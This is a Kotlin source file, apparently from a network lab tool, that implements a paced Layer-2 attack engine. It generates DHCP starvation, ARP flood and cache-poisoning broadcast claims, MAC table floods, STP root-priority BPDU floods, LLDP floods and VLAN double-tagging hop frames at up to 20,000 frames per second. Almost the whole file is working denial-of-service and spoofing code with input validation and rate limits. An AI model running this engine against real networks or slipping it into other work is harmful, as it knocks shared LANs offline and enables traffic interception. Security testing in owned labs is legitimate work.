package com.erikraft.tool.network.ethdos

import java.io.Closeable
import java.util.Random
import java.util.concurrent.atomic.AtomicBoolean
import java.util.concurrent.atomic.AtomicLong
import java.util.concurrent.locks.LockSupport

/** Layer-2 techniques the wired lab can drive. */
enum class EthernetDosMode {
    DHCP_STARVATION,
    ARP_FLOOD,
    MAC_FLOOD,
    STP_FLOOD,
    LLDP_FLOOD,
    VLAN_HOP,
}

data class EthernetDosConfig(
    val mode: EthernetDosMode,
    val iface: String,
    val sourceMac: String = "",
    val sourceIp: String = "",
    val prefixLength: Int = 24,
    val targetIp: String = "",
    val ratePerSecond: Int = 500,
    val durationSeconds: Int = 30,
    val payloadBytes: Int = 1500,
    val outerVlan: Int = 1,
    val innerVlan: Int = 1,
) {
    /** Fail-closed validation. Any non-empty result means the engine must not start. */
    fun validationErrors(): List<String> {
        val errors = mutableListOf<String>()
        if (iface.isBlank() || !iface.matches(IFACE_PATTERN)) errors += "Interface name is invalid."
        if (ratePerSecond !in 1..MAX_RATE) errors += "Rate must be 1..$MAX_RATE packets per second."
        if (durationSeconds !in 0..MAX_DURATION) errors += "Duration must be 0..$MAX_DURATION seconds."
        if (payloadBytes !in 46..9000) errors += "Payload must be 46..9000 bytes."
        if (mode == EthernetDosMode.MAC_FLOOD && payloadBytes < 46) errors += "MAC flood needs at least 46 payload bytes."
        if (mode == EthernetDosMode.VLAN_HOP && (outerVlan !in 1..4094 || innerVlan !in 1..4094)) {
            errors += "VLAN IDs must be 1..4094."
        }
        if (mode.usesSourceMac) {
            if (runCatching { EthernetFrames.mac(sourceMac) }.isFailure) errors += "Source MAC is invalid."
        }
        if (mode.usesSourceIp) {
            val ip = runCatching { EthernetFrames.ipv4(sourceIp) }.getOrNull()
            if (ip == null) errors += "Source IPv4 is invalid."
            else if (prefixLength !in 0..32) errors += "Prefix length must be 0..32."
        }
        if (mode.usesTargetIp && targetIp.isNotBlank() &&
            runCatching { EthernetFrames.ipv4(targetIp) }.isFailure
        ) {
            errors += "Target IPv4 is invalid."
        }
        return errors
    }

    private val EthernetDosMode.usesSourceMac: Boolean
        get() = this == EthernetDosMode.ARP_FLOOD || this == EthernetDosMode.LLDP_FLOOD || this == EthernetDosMode.VLAN_HOP

    private val EthernetDosMode.usesSourceIp: Boolean
        get() = this == EthernetDosMode.ARP_FLOOD || this == EthernetDosMode.VLAN_HOP

    private val EthernetDosMode.usesTargetIp: Boolean
        get() = this == EthernetDosMode.ARP_FLOOD || this == EthernetDosMode.VLAN_HOP

    companion object {
        const val MAX_RATE = 20_000
        const val MAX_DURATION = 3_600
        const val MAX_PAYLOAD = 9_000
        private val IFACE_PATTERN = Regex("^[A-Za-z0-9_.:-]{1,16}$")
    }
}

data class DosStats(
    val sent: Long = 0,
    val failed: Long = 0,
    val bytes: Long = 0,
    val elapsedMs: Long = 0,
    val ratePerSecond: Long = 0,
    val finished: Boolean = false,
    val lastError: String? = null,
)

/** Destination of a well-formed Ethernet frame: a raw NIC, or a capture file for dry runs. */
interface FrameSink : Closeable {
    val description: String
    fun send(frame: ByteArray)
}

/**
 * Single-threaded, token-paced frame generator.
 *
 * The pacing loop is bounded by both a duration and a rate; every frame counts, and a run of
 * failures aborts instead of spinning on a dead NIC. `stop()` is idempotent and closes the sink.
 */
class EthernetDosEngine(
    private val config: EthernetDosConfig,
    private val sink: FrameSink,
    private val listener: (DosStats) -> Unit = {},
    private val random: Random = Random(),
) {
    private val running = AtomicBoolean(false)
    private val sent = AtomicLong(0)
    private val failed = AtomicLong(0)
    private val bytes = AtomicLong(0)
    private var worker: Thread? = null

    @Volatile
    private var lastError: String? = null

    fun isRunning(): Boolean = running.get()

    fun start() {
        val errors = config.validationErrors()
        check(errors.isEmpty()) { errors.joinToString(" ") }
        check(worker == null) { "Engine has already been started." }
        running.set(true)
        val thread = Thread({ loop() }, "ethdos-${config.mode.name.lowercase()}")
        thread.isDaemon = true
        worker = thread
        thread.start()
    }

    fun stop() {
        if (!running.compareAndSet(true, false)) {
            worker?.let { joinAndClose(it) }
            return
        }
        worker?.let { joinAndClose(it) }
    }

    private fun joinAndClose(thread: Thread) {
        thread.interrupt()
        runCatching { thread.join(2_000) }
        if (worker === thread) worker = null
        runCatching { sink.close() }
    }

    private fun loop() {
        val generator = PacketGenerator(config, random)
        val startedAt = System.nanoTime()
        val durationNanos = config.durationSeconds.toLong() * 1_000_000_000L
        val intervalNanos = 1_000_000_000L / config.ratePerSecond
        var nextAt = startedAt
        var consecutiveFailures = 0
        var lastReport = 0L

        try {
            while (running.get()) {
                if (durationNanos > 0 && System.nanoTime() - startedAt >= durationNanos) break
                val frame = generator.next()
                try {
                    sink.send(frame)
                    sent.incrementAndGet()
                    bytes.addAndGet(frame.size.toLong())
                    consecutiveFailures = 0
                } catch (error: Exception) {
                    failed.incrementAndGet()
                    consecutiveFailures += 1
                    lastError = error.message ?: error.javaClass.simpleName
                    if (consecutiveFailures >= MAX_CONSECUTIVE_FAILURES) break
                }

                val now = System.nanoTime()
                if (now - lastReport >= REPORT_INTERVAL_NANOS) {
                    lastReport = now
                    listener(snapshot(startedAt, finished = false))
                }

                nextAt += intervalNanos
                val waitNanos = nextAt - System.nanoTime()
                if (waitNanos > 0) parkInterruptibly(waitNanos.coerceAtMost(MAX_PARK_NANOS))
                else nextAt = System.nanoTime()
            }
        } finally {
            running.set(false)
            listener(snapshot(startedAt, finished = true))
        }
    }

    private fun parkInterruptibly(nanos: Long) {
        if (nanos <= 0) return
        LockSupport.parkNanos(nanos)
        if (Thread.interrupted()) running.set(false)
    }

    private fun snapshot(startedAt: Long, finished: Boolean): DosStats {
        val elapsedMs = (System.nanoTime() - startedAt) / 1_000_000L
        val rate = if (elapsedMs <= 0) 0 else sent.get() * 1_000L / elapsedMs
        return DosStats(sent.get(), failed.get(), bytes.get(), elapsedMs, rate, finished, lastError)
    }

    private class PacketGenerator(
        private val config: EthernetDosConfig,
        private val random: Random,
    ) {
        private val sourceMac = config.sourceMac.takeIf { it.isNotBlank() }?.let(EthernetFrames::mac)
        private val sourceIp = config.sourceIp.takeIf { it.isNotBlank() }?.let(EthernetFrames::ipv4) ?: 0
        private val targetIp = config.targetIp.takeIf { it.isNotBlank() }?.let(EthernetFrames::ipv4)
        private val network = sourceIp and EthernetFrames.networkMask(config.prefixLength)
        private var counter = 0

        fun next(): ByteArray = when (config.mode) {
            EthernetDosMode.DHCP_STARVATION -> {
                val clientMac = EthernetFrames.randomLocallyAdministeredMac(random)
                EthernetFrames.dhcpDiscover(clientMac, random.nextInt(), "android-${counter++ and 0xFFFF}")
            }
            EthernetDosMode.ARP_FLOOD -> {
                val claimedIp = EthernetFrames.randomIpv4InSubnet(random, network, config.prefixLength)
                val claimedMac = EthernetFrames.randomLocallyAdministeredMac(random)
                EthernetFrames.arpReply(
                    senderMac = claimedMac,
                    senderIp = claimedIp,
                    targetMac = targetMacForArp(),
                    targetIp = targetIp ?: claimedIp,
                )
            }
            EthernetDosMode.MAC_FLOOD -> EthernetFrames.camFloodFrame(random, config.payloadBytes)
            EthernetDosMode.STP_FLOOD -> EthernetFrames.stpConfigurationBpdu(random, rootPriority = 0)
            EthernetDosMode.LLDP_FLOOD -> EthernetFrames.lldpFrame(
                chassisMac = EthernetFrames.randomLocallyAdministeredMac(random),
                systemName = LLDP_NAMES[counter++ % LLDP_NAMES.size],
            )
            EthernetDosMode.VLAN_HOP -> EthernetFrames.doubleTaggedFrame(
                destinationMac = EthernetFrames.mac(EthernetFrames.BROADCAST_MAC),
                sourceMac = sourceMac ?: error("Validated source MAC missing"),
                outerVlan = config.outerVlan,
                innerVlan = config.innerVlan,
                payload = EthernetFrames.arpRequest(
                    senderMac = sourceMac ?: error("Validated source MAC missing"),
                    senderIp = sourceIp,
                    targetIp = targetIp ?: 0,
                ).copyOfRange(14, EthernetFrames.MIN_FRAME_BYTES),
            )
        }

        private fun targetMacForArp(): ByteArray {
            // Without an ARP table the frame is a gratuitous broadcast claim, which is what a
            // cache-poisoning sweep uses anyway. A known target would narrow the blast radius.
            return EthernetFrames.mac(EthernetFrames.BROADCAST_MAC)
        }
    }

    companion object {
        private const val MAX_CONSECUTIVE_FAILURES = 100
        private const val MAX_PARK_NANOS = 20_000_000L
        private const val REPORT_INTERVAL_NANOS = 250_000_000L
        private val LLDP_NAMES = listOf(
            "core-sw-01", "edge-sw-02", "lab-access-3", "uplink-4", "dist-5", "wan-edge-6",
        )
    }
}
